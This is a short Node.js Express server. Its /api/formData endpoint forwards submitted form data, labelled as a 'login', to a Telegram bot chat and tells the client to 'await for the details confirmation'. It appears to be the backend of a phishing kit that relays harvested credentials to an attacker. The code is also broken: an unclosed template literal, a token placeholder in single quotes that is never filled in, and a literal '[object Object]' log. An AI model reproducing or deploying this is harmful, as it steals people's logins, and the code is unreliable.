require('dotenv').config();
const express = require('express');
const fetch = require('node-fetch');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(path.join(__dirname, '..', 'frontend')));

// Endpoint that receives order data from frontend
app.post('/api/formData', async (req, res) => {
  try {
    const payload = req.body;

    if (!payload || typeof payload !== 'object' ) {
      return res.status(400).json({ ok: false, error: 'Missing "login" field' });
    }

    const text = `🛒 Newl login Received\n\nformData: ${payload};

    const telegramUrl = 'https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/sendMessage';

    const tgResponse = await fetch(telegramUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: process.env.TELEGRAM_CHAT_ID,
        text: text
      })
    });

    const tgData = await tgResponse.json();

    if (!tgData.ok) {
      console.error('Telegram API error:', tgData);
      return res.status(500).json({ ok: false, error: tgData.description });
    }

    console.log(`✅ Forwarded to Telegram: "[object Object]"`);
    res.json({ ok: true, message: 'await for the details confirmation'});
  } catch (err) {
    console.error('Server error:', err);
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 Server listening on 0.0.0.0:${PORT}`);
});
